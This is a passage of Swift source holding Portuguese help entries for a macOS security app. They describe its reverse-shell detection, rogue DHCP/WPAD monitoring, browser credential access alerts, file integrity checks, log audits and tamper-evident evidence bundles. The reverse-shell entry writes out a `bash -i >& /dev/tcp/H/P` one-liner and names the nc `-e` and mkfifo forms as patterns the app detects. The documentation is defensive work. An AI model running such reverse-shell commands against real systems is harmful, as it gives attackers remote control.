                • Como funciona: a cada 4 segundos lê com a libproc a lista de processos e os descritores de ficheiro abertos de cada um. Não executa comandos externos como o lsof e nunca lê o conteúdo da ligação. Quando a extensão de rede do RoamSwitch está instalada, o processo que tem uma ligação TCP de saída também é examinado de imediato, assim que a extensão vê a ligação. A verificação de 4 em 4 segundos continua como antes, com ou sem a extensão.
                • O que deteta: (1) uma shell ou intérprete (sh, bash, zsh, python, perl, ruby, php, node e semelhantes) cuja entrada (fd 0) e saída (fd 1) são a mesma ligação TCP de saída estabelecida (`bash -i >& /dev/tcp/H/P 0>&1`, ou uma linha de Python que assume um socket com dup2). (2) nc, ncat ou socat que ligam um programa à ligação com `-e`, `--exec` ou `exec:`. (3) um nc ao lado de uma shell iniciada pelo mesmo processo pai, cuja entrada e saída são pipes (o ciclo com `mkfifo`; o nc que vem com o Mac não tem `-e`, por isso usa-se esta forma).
                • Que destinos vigia: por predefinição só endereços públicos. A rede local doméstica, o Tailscale (100.64.0.0/10) e os contentores não são vigiados, para que o desenvolvimento remoto e o ProxyCommand não causem falsos alarmes. A opção de menu «Deteção de shell reverso: incluir pares da rede local» (ou `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`) acrescenta-os; o loopback nunca é vigiado.
                • O que conta como de saída: uma ligação aceite numa porta de escuta, ou com porta local abaixo de 49152, não é tratada como shell reverso.
                • Quando avisa: só se vir o mesmo estado em duas análises seguidas, uma vez por processo. O mesmo nome de programa para o mesmo destino é comunicado no máximo uma vez a cada 15 minutos.
                • Só aviso: nunca termina o processo nem corta a rede por si.
                • Limites: a app lê os processos do utilizador com sessão iniciada e o auxiliar root lê os de outras contas, incluindo root. Um auxiliar mais antigo do que a app não é consultado, e então um processo de root não é visível. Não são vigiados os programas com um nome fora da lista, nem as ligações a endereços privados enquanto essa opção de menu estiver desligada. Um shell reverso apenas escrito num ficheiro de script não é visível até se ligar.
                • Lista de permitidos: para um programa que reconheça, use «Adicionar a última deteção de shell reverso à lista de permitidos…» para o adicionar como «nome@destino».
                • A regra `exec.reverse_shell_argv` do gravador de execução de processos (feat_exec_recorder) deteta no arranque a forma escrita numa linha de comandos. Esta função deteta o estado real depois de ligado.
                • É desativada automaticamente se a licença Pro for perdida.
                """,
                recommendation: "Quando avisar, verifique o caminho do programa e o seu processo pai. Se não o reconhecer, termine o processo e desligue a rede antes de investigar."
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "Monitorização de alterações às definições de rede (DHCP falso e WPAD, Pro)",
                summary: "Compara os servidores DNS, o router e a configuração automática de proxy (PAC) distribuídos pela rede ligada com o que essa mesma rede deu antes e avisa de qualquer diferença. É uma pista de um servidor DHCP falso ou de um ataque de intermediário com WPAD. Só Pro, ativada por predefinição.",
                details: """
                • Como abrir: ative ou desative com o item da barra de menus «🌐/✅ Vigiar alterações às definições de rede (Pro)».
                • Como funciona: recebe as alterações do armazém de configuração do sistema do macOS (SCDynamicStore), espera alguns segundos e lê o DNS e o router das interfaces com fios e Wi-Fi (en). Não usa comandos externos nem tráfego de rede.
                • Com o que compara: uma rede distingue-se pelo nome Wi-Fi (SSID) ou, se o nome não puder ser lido e nas redes com fios, pelo endereço de hardware do router. Uma rede vista pela primeira vez é apenas memorizada, sem aviso.
                • Alterações que comunica: (1) um servidor DNS nunca visto nessa rede (excluem-se o endereço do próprio router, os resolvedores públicos conhecidos e o DNS seguro do RoamSwitch). (2) um router nunca visto e um servidor DNS nunca visto que surgem em conjunto, que é o que distribui um servidor DHCP falso e o aviso recomenda deixar de usar a rede se não reconhecer a alteração. (3) uma configuração automática de proxy (PAC) de um anfitrião nunca visto. (4) a «deteção automática de proxy» (WPAD) recém-ativada. Se o próprio router for novo e distribuir também o seu endereço como servidor DNS, é mostrado o mesmo aviso (router novo mais servidor DNS novo); o endereço do router só é excluído quando o router já é conhecido.
                • O que ignora: um router que muda sozinho é apenas recordado (a troca é habitual, e as alterações do gateway são cobertas pelo histórico de redes e pela vigilância ARP). VPN, Tailscale e outros túneis (utun, etc.) não são lidos. O DNS guardado nas definições de um serviço (por si, por um perfil de configuração ou pelo DNS seguro do RoamSwitch) não vem da rede e não é comparado com o histórico da rede (o ponto seguinte trata disso). Um perfil DNS-over-HTTPS não aparece aqui. Numa rede que mostrou três ou mais routers (campus ou escritório com uma sub-rede por local), um router novo é tratado como normal.
                • DNS guardado: um servidor DNS novo nas definições guardadas de um serviço com fios ou Wi-Fi (escrito por `networksetup -setdnsservers` ou pelo painel Rede das Definições do Sistema) é comunicado uma vez, como aviso fraco. Ficam excluídos o endereço do próprio router, o loopback, os resolvedores públicos conhecidos, o DNS seguro do RoamSwitch e tudo o que esse serviço já tinha guardado. Não se consegue saber quem escreveu a definição guardada, por isso uma alteração feita por si parece igual; aceite-a no menu para a registar como conhecida. A primeira leitura depois de a vigilância arrancar e um serviço visto pela primeira vez são apenas aprendidos. Os serviços de túneis (utun, etc.) não são lidos.
                • Aceitar: o mesmo aviso é enviado uma só vez. Para uma alteração cujo motivo conhece, como a troca do router, escolha no menu «Atualizar a referência das definições de rede para o estado atual…» para registar o estado presente como o próprio dessa rede. Nunca aceita por si.
                • Relação com a auditoria: o item «Deteção automática de proxy (WPAD / PAC)» (proxy_autodiscovery) verifica se o WPAD ou um PAC fornecido pela rede está em vigor neste momento.
                • Só aviso: não altera nenhuma definição e não bloqueia nada.
                • Limites: um servidor DHCP falso em si não é visível; só a diferença no seu resultado é uma pista. Um servidor falso que distribua os mesmos DNS e router de antes não é encontrado. O macOS não tem LLMNR. O serviço de nomes NetBIOS (netbiosd) existe no macOS, mas a adulteração das suas respostas não é monitorizada. O mDNS (Bonjour) é uma funcionalidade que funciona como previsto e não é tratado como constatação.
                • É desativada automaticamente se a licença Pro for perdida.
                """,
                recommendation: "Quando avisar, verifique o nome da rede e os servidores DNS ou o router apresentados. Se mudou de router ou de operador, aceite; se não o reconhecer, deixe de usar essa rede."
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "Monitorização de acesso às credenciais do navegador (Pro, desativada por predefinição)",
                summary: "Avisa quando um programa que não é o navegador lê o ficheiro em que um navegador guarda as palavras-passe ou os cookies. Só Pro, desativada por predefinição, só aviso. Os programas que reconhece, como um de cópias de segurança, podem ser excecionados.",
                details: """
                • Como abrir: item de menu «Monitorização de acesso às credenciais do navegador (Pro)». Está desativada por predefinição, mesmo com Pro. Sabe quem abriu o ficheiro pela extensão Endpoint Security; sem a extensão vigia os ficheiros por si e procura o programa depois com lsof, o que pode não conseguir identificar o programa.
                • O que vigia: os ficheiros de palavras-passe e cookies guardados do Chrome, Brave, Edge, Vivaldi, Chromium, Arc, Opera e Opera GX (Login Data, Cookies), do Firefox (logins.json, key4.db, cookies.sqlite) e Cookies.binarycookies do Safari só quando o macOS deixa o RoamSwitch ler essa pasta. Uma leitura do próprio navegador não é avisada.
                • O aviso: indica o armazenamento, o programa (caminho completo e PID), o seu processo pai e o seu comando. A leitura por um programa desconhecido pode ser malware que rouba credenciais (MITRE T1539). Só aviso: nunca corta a rede.
                • Exceções (Pro): um programa de cópias de segurança como rsync, restic ou Carbon Copy Cloner lê estes ficheiros por conceção. Use o botão do aviso, ou escreva uma entrada no item de menu «Avisos de credenciais do navegador parados…». Uma entrada é um ID de equipa de assinatura (todos os programas desse programador; a assinatura tem de ser válida) ou um caminho de programa (exatamente esse caminho; outro ficheiro posto depois no mesmo caminho também coincide, porque um caminho não tem assinatura). Uma entrada não expira; a lista aceita até 64 entradas e os botões dos avisos podem ser usados 20 vezes por dia. «Retomar todos os avisos parados» na janela esvazia a lista.
                • Sem botão para ferramentas gerais: o aviso sobre uma shell, um intérprete ou uma ferramenta de rede como sh, python ou curl não tem botão, porque excecioná-lo esconderia todos os scripts executados através dele. Uma entrada assim só se adiciona escrevendo-a na janela.
                • O que faz um acesso excecionado: não há faixa nem entrada no histórico de avisos. É registado como informação («excecionado pela pessoa») no registo de atividade de segurança (`get_incident_timeline`, source browserCredentialWatch) e não aparece em `recentEvents` de `get_browser_credential_watch_status`. A monitorização continua ativa e conta como ativa.
                • MCP: a entrada `browserCredentialWatchGuard` de `get_guard_status` inclui `userExclusionCount` e `userExclusions` (kind, value, developerName, addedAt, source), só de leitura. Por MCP não se pode adicionar nenhuma exceção. `source` indica como a entrada foi adicionada (um botão do aviso ou escrita à mão); as entradas guardadas por uma versão anterior não o têm.
                """,
                recommendation: "Se não foi você a configurar o programa, trate o aviso como real: descubra de onde vem o programa, termine-o e altere as palavras-passe guardadas nesse navegador. Abra exceções apenas para programas que instalou de propósito, como uma ferramenta de cópias de segurança."
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresPtPTAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "Monitorização de adulteração de ficheiros críticos do sistema (Critical Path FIM) (Pro)",
                summary: "Regista uma referência SHA-256 de ficheiros críticos como sudoers, a configuração SSH, PAM e hosts, que atualizações legítimas do sistema ou instalações de apps quase nunca alteram, e avisa-o de qualquer modificação, eliminação ou novo ficheiro.",
                details: """
                • Ficheiros: `/etc/sudoers`, tudo o que está em `/etc/sudoers.d/`, tudo o que está em `/etc/pam.d/`, `/etc/ssh/sshd_config`, tudo o que está em `/etc/ssh/sshd_config.d/`, `/etc/hosts`, e o `~/.ssh/authorized_keys` do root. São apenas acessíveis pelo root, pelo que o auxiliar privilegiado calcula os hashes.
                • Quando: os FSEvents em `/etc`, `/etc/pam.d` e `/etc/ssh` desencadeiam uma nova análise quase em tempo real, com uma análise horária como rede de segurança.
                • Referência: capturada na primeira análise. Uma alteração ou eliminação detetada nunca é adotada automaticamente como nova referência, pelo que a deteção persiste até uma pessoa a rever; o mesmo estado não é notificado de novo, qualquer alteração posterior é. Um ficheiro novo ou eliminado em `/etc/ssh/sshd_config.d/` é notificado uma vez e depois refletido na referência. sudoers, sudoers.d, PAM (`/etc/pam.d/`) e o authorized_keys do root são deteções protegidas: nada aí é aceite automaticamente, incluindo ficheiros novos ou eliminados, e nem o filtro de notificações repetidas nem uma janela de manutenção retêm os seus alertas (feat_automation_safety). `/etc/pam.d/sudo_local`, criado ao ativar o Touch ID para sudo, é notificado uma vez e mantém-se como deteção até ser aceite. Quando um ficheiro PAM muda após uma atualização do macOS, o alerta indica-o. Para as aceitar: Proteção contra malware → «Atualizar a referência dos ficheiros críticos para o estado atual…», que mostra primeiro a lista de diferenças.
                • Aviso de ponto cego: se o auxiliar não puder ser contactado durante 3 análises seguidas, é avisado de que a deteção de adulteração não está a funcionar.
                • Nota: enquanto a Proteção de links funciona na sua alternativa via hosts, o próprio RoamSwitch pode reescrever a sua secção gerida de `/etc/hosts`. Os LaunchAgents / Daemons são cobertos por feat_persistence_monitor_guard.
                • Predefinição: ativa-se automaticamente na primeira ativação da Pro. Menu: Proteção contra malware → «Monitorizar periodicamente ficheiros críticos do sistema quanto a adulterações (Pro)».
                • Pista SSH: a notificação acrescenta as sessões SSH iniciadas no mesmo período (desde 30 minutos antes da alteração): origem, conta, método de autenticação e se a sessão ainda está aberta. É apenas uma pista baseada na coincidência de horas e não indica se essa sessão alterou o ficheiro (este Mac não regista que processo escreveu nele). Se não foi encontrado nenhum início de sessão SSH, indica-o.
                """,
                recommendation: "Quando for avisado, verifique se foi você a fazer a alteração (por exemplo, `sudo visudo` ou uma edição de configuração). Se não, examine o ficheiro de imediato e pondere mudar a sua palavra-passe."
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Auditoria de registos de segurança do Mac (manual, deteção de anomalias de modelo, cópia para consulta com IA)",
                summary: "Extrai do registo unificado do macOS as falhas de sudo, ligações SSH, bloqueios do Gatekeeper, deteções do XProtect e eventos de autenticação, e também lista novos padrões de registo e picos de frequência (anomalias de modelo). Disponível na edição gratuita.",
                details: """
                • Abrir: «Auditoria de segurança Mac» → «📜 Auditoria de registos de segurança do Mac…», ou a ferramenta MCP `audit_security_logs`.
                • Período: últimas 24 horas, 3 dias ou 7 dias.
                • Cartões de resumo: falhas de Sudo, ligações SSH, bloqueios do Gatekeeper, deteções do XProtect, anomalias de modelo. Pode filtrar por categoria e pesquisar.
                • Anomalias de modelo: as linhas de registo são transformadas em modelos ao mascarar as partes variáveis (endereços IP, endereços hexadecimais, números). Isto faz sobressair padrões nunca vistos neste Mac ([novo]) e picos bem acima da sua frequência habitual ([pico z=…], pontuação z de 3 ou mais). A frequência de cada padrão é aprendida após 3 observações, após o que um volume normal deixa de alertar.
                • Veredito em linguagem simples: um assistente baseado em regras no dispositivo resume o resultado para não especialistas com pontos concretos a verificar (sem API externa).
                • Saída: «Copiar relatório», «Copiar materiais para consulta com IA» (copia uma pergunta mais os registos para colar no Claude, ChatGPT e semelhantes; o RoamSwitch não envia nada), e «Exportar CSV (Pro)».
                """,
                recommendation: "Execute-a quando continuarem a chegar notificações suspeitas ou o Mac se comportar de forma estranha, e verifique se há deteções do XProtect ou um aumento de falhas de sudo."
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "Auditoria periódica de registos (Pro)",
                summary: "Executa a auditoria de registos em segundo plano de hora a hora. Só notifica as linhas cujo tipo e próximo passo são claros, como falhas de autenticação e alterações de permissões. As anomalias estatísticas cujo tipo não é possível determinar não são notificadas; ficam registadas no histórico de notificações.",
                details: """
                • Agendamento: de hora a hora, analisando a última hora. A primeira análise corre cerca de 10 segundos depois de ativar; como inclui os registos de arranque da própria app, essa execução só aprende e nunca notifica.
                • Tipos notificados: recusas do sudo (palavra-passe errada, etc.), inícios de sessão SSH falhados e bem-sucedidos, falhas de autenticação de administrador, reposições de permissões de privacidade, bloqueios do Gatekeeper, avisos do kernel (panic, watchdog), erros de disco e do sistema de ficheiros e falhas repetidas de uma app (3 ou mais vezes numa análise). A gravidade está fixada por tipo e não depende do tamanho de uma estatística.
                • Notificação: a conclusão, o que fazer e a causa, e depois o programa e a sua assinatura, quando apareceu pela primeira vez, a frequência anterior desse tipo e o comando `log show` que mostra as linhas.
                • Só no histórico de notificações: as execuções com direitos de administrador (por exemplo uma autenticação de administrador bem-sucedida). Os novos padrões e picos de frequência cujo tipo não é possível determinar são registados como um único item, «Auditoria de registos: novos padrões sem classificação: N», sem notificação.
                • Partilhado com a auditoria manual: usa a mesma análise e a mesma base aprendida que a «Auditoria de registos de segurança do Mac» manual e a ferramenta MCP `audit_security_logs`. Enquanto a auditoria periódica de registos está a funcionar (ativada e com o Pro ativo), uma auditoria através do MCP apenas examina e responde: não altera a base aprendida nem o histórico de notificações, pelo que a auditoria periódica seguinte avisa na mesma sobre o que o MCP encontrou primeiro.
                • Predefinição: ativa-se automaticamente na primeira ativação do Pro. Menu: Proteção contra malware → «Auditoria periódica de registos (Pro)».
                """,
                recommendation: "Quando chegar uma notificação, cole no Terminal o comando da linha «Verificar» para ver as linhas. Se foi uma ação sua (o seu sudo, a sua falha de início de sessão), não é preciso fazer nada."
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "Linha temporal de incidentes de contenção (registo unificado, correspondência com MITRE ATT&CK)",
                summary: "Guarda as quatro respostas automáticas (falsificação de ARP, ficheiros-isco de ransomware, corte ligado ao XProtect, bloqueio automático de porta desconhecida) num único registo cronológico no dispositivo, para que possa rever mais tarde o que aconteceu, o que foi feito e quando foi resolvido.",
                details: """
                • Registado: hora, origem, gravidade, resumo, nome do processo e PID (se conhecido), ação tomada, e hora e motivo da resolução (libertado manualmente, libertado automaticamente por tempo esgotado, ou adicionado à lista de permissões).
                • MITRE ATT&CK: um identificador de técnica só é adicionado quando a correspondência é certa (falsificação de ARP = T1557; ficheiro-isco eliminado ou renomeado = T1485; cifragem = T1486; outra adulteração = T1565). Nada é adivinhado.
                • Armazenamento: `~/Library/Application Support/RoamSwitch/containment_incident_timeline.json` (os 200 mais recentes). Nunca é enviado para lado nenhum.
                • A ferramenta MCP `get_incident_timeline` devolve esta linha temporal unificada (útil para triagem com uma IA local durante um Air-Gap). O histórico por proteção também está disponível através de `get_canary_status`, `get_port_anomaly_incidents` e `get_runtime_threat_status`.
                • Quando um pacote de provas é guardado, a gravação junta-se como registo sob o da deteção, e o registo da deteção recebe o nome do pacote e o SHA-256 do seu manifesto. A ligação só é feita se o id do registo que a originou for conhecido, nunca apenas pela proximidade no tempo. `get_incident_timeline` acrescenta parentEventID, rootEventID e evidenceRefs só onde existem. `get_incident_timeline` também verifica cada pacote indicado por evidenceRefs contra a cadeia de ancoragem tal como está agora e devolve o resultado em evidenceChecks (matches, bundle_missing, manifest_altered, ref_changed, chain_broken, not_anchored, unchecked); stale é true quando a referência já não corresponde à cadeia.
                • Quando o ficheiro de registo não pode ser lido (danificado ou sem permissão), é indicado como ilegível em vez de uma lista vazia (janela do registo de atividade; recordFile é unreadable em `get_incident_timeline`). Um ficheiro danificado é posto de lado como .bak antes de escrever o próximo registo (não é substituído nem apagado).
                • Cadeia dos registos: cada registo guarda o hash do anterior (prevHash, SHA-256). Se uma parte dos registos foi alterada ou removida e a cadeia não confere, a janela do registo de atividade mostra uma faixa, e `get_incident_timeline` indica-o em chain e chainBreak. É só um aviso: todos os registos legíveis continuam a ser mostrados. Não há chave, por isso uma reescrita do ficheiro inteiro não é distinguida.
                • Entrada perdida: quando a entrada da proteção que criou um registo se perdeu entre 5 minutos antes e 1 minuto depois (ou está perdida agora), o registo recebe blindNear, e o registo de atividade indica que eventos relacionados podem ter passado despercebidos.
                • Agrupamento: além dos processos ligados à mesma causa pelo programa que os iniciou e do mesmo processo, os incidents de `get_incident_timeline` agrupam também os registos sobre o mesmo endereço remoto (origem SSH, origem de uma varredura de portas, par de uma reverse shell; dentro de 60 minutos) e os da mesma sessão SSH (sshSession). O agrupamento é uma estimativa automática, não a prova de um único ataque.
                """,
                recommendation: "Após um corte automático, reveja esta linha temporal juntamente com o histórico de notificações para encontrar a causa e evitar que se repita."
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "Deteções protegidas, janela de manutenção, e registo e limites das respostas automáticas",
                summary: "As deteções que exigem sempre uma pessoa (deteções protegidas) são definidas num só lugar, e os seus alertas nunca são retidos. Cada bloqueio, pausa e isolamento automático é registado e confirmado no estado real; o que passar do âmbito definido das respostas automáticas fica apenas como recomendação.",
                details: """
                • Deteções protegidas: a leitura de uma credencial isco (honeytoken) e as alterações a sudoers e sudoers.d, PAM (`/etc/pam.d/`) e ao authorized_keys do root. Não lhes aplicam o filtro de notificações repetidas, a janela de manutenção nem qualquer aceitação automática numa referência. Uma alteração do PAM após uma atualização do macOS também não é aceite automaticamente; o alerta indica que foi encontrada após a atualização. Só «Atualizar a referência dos ficheiros críticos para o estado atual…» as aceita na referência.
                • Janela de manutenção: menu → «Recuperação e desinstalação» → «Iniciar uma janela de manutenção…». Escolha 1, 2 ou 4 horas; o motivo é obrigatório. É necessária a palavra-passe de um administrador, e o auxiliar privilegiado guarda-a com permissões de root. Durante a janela, as notificações que não são deteções protegidas ficam no histórico de notificações sem faixa nem som, e no fim é mostrado um resumo uma vez. A deteção e as respostas automáticas continuam.
                • Registo das respostas automáticas: o bloqueio de uma origem SSH, o bloqueio de uma origem de análise de portas, o Air-Gap, a pausa de um processo e o bloqueio de uma conta de servidor web são registados pelo auxiliar privilegiado antes e depois de correrem (`/Library/Application Support/RoamSwitch/action_journal.jsonl`, só o root lê e escreve). Depois de cada um, as regras do pf (`pfctl -sr`) ou o estado do processo são lidos de novo, e só fica marcado como feito se estiver em efeito. Se o auxiliar reiniciou a meio, o registo é fechado no arranque a partir do estado real. Os ficheiros em quarentena são registados pela app no seu próprio registo.
                • Recuperação de emergência da rede: primeiro são anuladas, da mais recente para a mais antiga, as respostas de rede registadas (Air-Gap, bloqueios de origens SSH, bloqueios de origens de análise); depois são repostos os itens habituais. Os processos em pausa e as contas bloqueadas são libertados nos seus próprios ecrãs.
                • Limites das respostas automáticas: menu → «Recuperação e desinstalação» → «Limites das respostas automáticas…». Defina até onde podem ir as respostas automáticas (nada / até bloquear uma origem / até pausar um processo / até ao Air-Gap). O que passar disso não é feito, e é notificado «Uma resposta automática passou a ser uma recomendação» (uma vez por hora e por tipo). As respostas feitas à mão não têm limite. Alterá-los exige a palavra-passe de um administrador.
                • Nada disto pode ser alterado a partir de um agente de IA (MCP).
                """,
                recommendation: "Se souber que trabalhos ou uma atualização vão gerar muitas notificações, use uma janela de manutenção e depois verifique o resumo e o histórico de notificações."
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "Pacotes de provas de incidentes e deteção de adulteração",
                summary: "Os pacotes de provas guardados automaticamente quando se contém um ransomware ou uma ameaça em execução são verificados depois, com um registo em cadeia mantido fora dos pacotes, para ver se foram alterados. É deteção de adulteração, não prevenção.",
                details: """
                • Gravação: ao conter um ransomware ou uma ameaça em execução, a lista de processos, as ligações de rede, os ficheiros alterados recentemente nas pastas vigiadas e (se for identificado) os ficheiros abertos do processo suspeito são guardados como um pacote em `~/Library/Application Support/RoamSwitch/incident-evidence/`. O manifest.json contém o SHA-256 de cada ficheiro. Não se incluem uma captura de pacotes nem a memória do processo. Também são guardados os endereços, as portas e os estados dos sockets TCP e UDP do processo suspeito (`process/network.json`; não o que foi enviado). Exceção: se ativar a «Pré-captura de pacotes» opcional (desativada por predefinição, Pro), o tráfego dos últimos segundos é guardado com cada pacote cortado no fim dos seus cabeçalhos (sem conteúdo; `packet_preroll/`, com o SHA-256 de cada ficheiro). A captura em si escreve os primeiros 96 bytes de cada pacote (os cabeçalhos e, se forem curtos, um pouco do conteúdo) numa pasta que só o root pode ler, apenas durante um curto período recente.
                • Ligação: manifest.json inclui o id do registo de deteção que iniciou a gravação (só quando é conhecido). Na cronologia de incidentes, o registo de deteção aponta para este pacote pelo nome.
                • Cadeia: o SHA-256 do manifesto do pacote é escrito, linha a linha e juntamente com o hash da linha anterior, em `chain.log`, fora do pacote (na mesma pasta incident-evidence, 0600). Uma escrita só é confirmada depois de ser descarregada para o disco (F_FULLFSYNC).
                • Verificação: a ferramenta MCP só de leitura `get_forensic_evidence_bundles` devolve um valor `integrity` para cada pacote: `verified`, `manifest_altered`, `artifact_altered:<nome>`, `artifact_missing:<nome>`, `not_anchored` (um pacote criado antes da cadeia, ou cuja linha foi removida) ou `chain_broken` (a cadeia está quebrada e a parte legível não tem nenhuma linha deste pacote, pelo que não pode ser verificado). Devolve também `chainOk` e `chainBrokenAt` para toda a cadeia e `missingBundles` para os pacotes que a cadeia indica e que desapareceram.
                • Marca de início e cabeça da cadeia: um registo novo começa com uma marca de início (uma linha para o pacote `@genesis`). Num registo que a tenha, um pacote capturado depois da marca mas sem linha fica `anchor_removed` (a sua linha foi cortada do fim); um pacote anterior à marca continua `not_anchored`. `get_forensic_evidence_bundles` e `get_incident_timeline` devolvem também `chainHead` (`seq` é o número de linhas, `chain` o hash da última). Guarde-o fora deste Mac e volte a passá-lo mais tarde como `witness` (`SEQ:HASH`): `chainWitness` será então `consistent`, `truncated` (menos linhas do que antes), `diverged` (o hash dessa linha difere), `invalid` ou `chain_broken`. A cabeça de cada linha nova é também escrita no registo do sistema (etiqueta `roamswitch-evidence`). Cada manifesto regista quanto durou a captura (`durationMs`) e quando cada artefacto ficou pronto (`elapsedMs`).
                • Quando a cadeia deixa de ser contínua: não se acrescenta nenhuma linha a esse registo, para não esconder onde se quebrou. É guardado com um nome que começa por `chain-broken-`, é iniciado um registo novo e recebe uma única notificação. O registo novo começa com o nome e o SHA-256 do registo guardado. Os registos guardados nunca são eliminados. A causa é uma alteração do registo ou um defeito de versões anteriores, que podiam guardar dois pacotes ao mesmo tempo. `get_forensic_evidence_bundles` e `get_incident_timeline` listam os registos guardados em `earlierBrokenLogs` (`chainOk` refere-se apenas ao registo em uso). Um pacote guardado depois do ponto em que um registo guardado se quebrou aparece como `chain_broken`. Se houver demasiados registos guardados, não é iniciado um novo: mova-os para outra pasta como indica a notificação.
                • Limite: é deteção de adulteração, não prevenção. Quem consiga reescrever em simultâneo a pasta e o registo pode construir um histórico coerente.
                """,
                recommendation: "Antes de confiar num pacote cujo `integrity` não seja `verified`, verifique se a pasta foi modificada. `not_anchored` também aparece nos pacotes criados antes da cadeia."
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "Registo de atividade de segurança (pesquisa, filtros e um gráfico temporal em todos os incidentes)",
                summary: "Unifica a linha temporal de incidentes de contenção e as deteções confirmadas de malware em anexos de e-mail num único ecrã, pesquisável por palavra-chave, filtrável por categoria/gravidade e explorável através de um gráfico temporal.",
                details: """
                • Como abrir: menu «Auditoria de segurança Mac» → «📈 Registo de atividade de segurança…».
                • Fontes de dados: a linha temporal de incidentes de contenção (feat_containment_incident_timeline, os 200 mais recentes) combinada com as deteções de malware confirmadas pela proteção de transferências de webmail (feat_webmail_download_guard).
                • Filtros: categoria (falsificação de ARP, ficheiro-isco de ransomware, Air-Gap ligado ao XProtect, anomalia de porta, ClickFix, registo de execução, deteção de entropia de ransomware, honeytoken, vigilância de credenciais do navegador, deteção de shell inverso, vigilância das definições de rede, transferência perigosa), gravidade (todas/info/warning/critical), período (últimas 24 horas / últimos 3 dias / últimos 7 dias / todo o período), e pesquisa em texto livre (correspondência de subcadeia sem distinção entre maiúsculas e minúsculas no resumo, no detalhe e no nome da categoria).
                • Gráfico temporal: gráfico de barras com o número de deteções no período selecionado — barras horárias para uma janela de 72 horas ou menos, diárias além disso, com mudança automática. Clique numa barra para limitar a lista a essa janela horária; clique novamente para remover o filtro.
                • Limite de visualização: mostra até às 500 entradas mais recentes (uma mensagem avisa quando há mais e sugere estreitar os filtros).
                • Exportação: exportação para CSV (Pro). Nas exportações CSV (histórico de notificações, auditoria de registos, registo de atividade, análises de CVE e semelhantes), uma célula que começa por =, +, -, @, um tabulador ou um retorno de carro recebe um ' à frente, para que uma folha de cálculo não a execute como fórmula (um pacote npm @scope/pkg também recebe o ').
                • Diferença em relação a ecrãs semelhantes: a «Auditoria de registos de segurança do Mac» abrange outra fonte de dados, o próprio registo unificado do macOS (sudo, SSH, Gatekeeper, XProtect). O «Histórico de notificações» é o registo de 7 dias de cada notificação enviada pelo RoamSwitch. Este ecrã é o único local para pesquisar exclusivamente nas decisões de contenção do próprio RoamSwitch.
                """,
                recommendation: "Utilize-o para rever o que aconteceu após um corte automático, ou para comparar tendências de deteção por categoria e período."
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "Histórico de notificações (última semana)",
                summary: "Guarda todas as notificações enviadas pelo RoamSwitch durante 7 dias para que possa rever os avisos que perdeu. Eventos registados no histórico sem aviso, como a deteção de uma assinatura de teste EICAR, também aparecem aqui. Disponível na edição gratuita.",
                details: """
                • Abrir: «Auditoria de segurança Mac» → «🔔 Histórico de notificações…».
                • Retenção: 7 dias; as entradas mais antigas são removidas automaticamente sempre que é registada uma nova.
                • Conteúdo: hora, título e corpo, incluindo alertas de ameaça, eventos de ligação da Proteção de links, deteções de ClickFix e de chaves secretas, e cortes automáticos.
                • Assinatura de teste EICAR: o ficheiro de teste inofensivo padrão da indústria não é uma ameaça real, pelo que não é colocado em quarentena nem bloqueado e não aparece nenhum aviso; é apenas registado aqui. Isto aplica-se da mesma forma à proteção de descargas, verificações rápidas e verificações agendadas.
                • Idioma: os títulos e textos são mostrados no idioma definido agora na app, não no que estava ativo quando foram registados. As mudanças do nível de proteção e os avisos de reinício automático do watchdog também ficam registados. As notificações registadas antes deste suporte ficam no idioma em que foram registadas.
                • Um assistente de IA pode lê-lo através da ferramenta MCP `get_notification_history`.
                • Alertas do mesmo tipo: os alertas do mesmo tipo que só diferem nos valores (um número de porta, um endereço) mostram faixa e som no máximo uma vez a cada 10 minutos. Os retidos ficam ainda assim registados aqui de cada vez. As deteções protegidas (feat_automation_safety) e os avisos do estado de isolamento nunca são retidos por este mecanismo.
                """,
                recommendation: "Se perdeu uma notificação enquanto estava fora ou ocupado, verifique-a aqui."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "Proteção da área de transferência (aviso de colagem de chave de API e remoção de comandos ClickFix)",
                summary: "Vigia a área de transferência apenas no dispositivo, avisa quando uma chave de API ou uma chave privada foi copiada para que não a cole por engano, e limpa automaticamente a área de transferência quando copia um comando malicioso que um site de burla quer que execute (ClickFix). Ativa por predefinição na edição gratuita.",
                details: """
                • Monitorização: verifica alterações na área de transferência cerca de uma vez por segundo. O conteúdo nunca é enviado nem armazenado.
                • Chaves detetadas: chaves de API e tokens da OpenAI, Anthropic, GitHub, AWS, Hugging Face, Google AI / Gemini, Slack e Stripe, além de chaves privadas RSA / SSH. Também frases-semente de carteiras cripto (BIP39) e chaves privadas Bitcoin (WIF/BIP32), ambas verificadas por checksum para reduzir falsos positivos.
                • Para chaves secretas: apenas notificação («Chave confidencial detetada na área de transferência»); a área de transferência não é limpa, uma vez que uma chave divulgada ainda pode ser revogada e renovada posteriormente.
                • Para comandos ClickFix: notificação («Comando suspeito detetado na área de transferência») e a área de transferência é limpa de imediato, impedindo a colagem seja para onde for: Terminal, Editor de Scripts, Spotlight ou outro local. Isto complementa feat_clickfix_guard, que vigia o histórico da shell.
                """,
                recommendation: "Depois de copiar uma chave de API, tenha cuidado com o local onde a cola, especialmente em chats de IA e formulários web. Se a partilhou por engano, revogue-a e renove-a de imediato."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "Auditoria manual de fugas de segredos / chaves de API (colar texto ou analisar uma pasta inteira)",
                summary: "Uma ferramenta de auditoria a pedido que verifica instantaneamente o texto colado ou analisa uma pasta de forma recursiva, mostrando números de linha, valores mascarados e passos de revogação para cada tipo de chave. Disponível na edição gratuita.",
                details: """
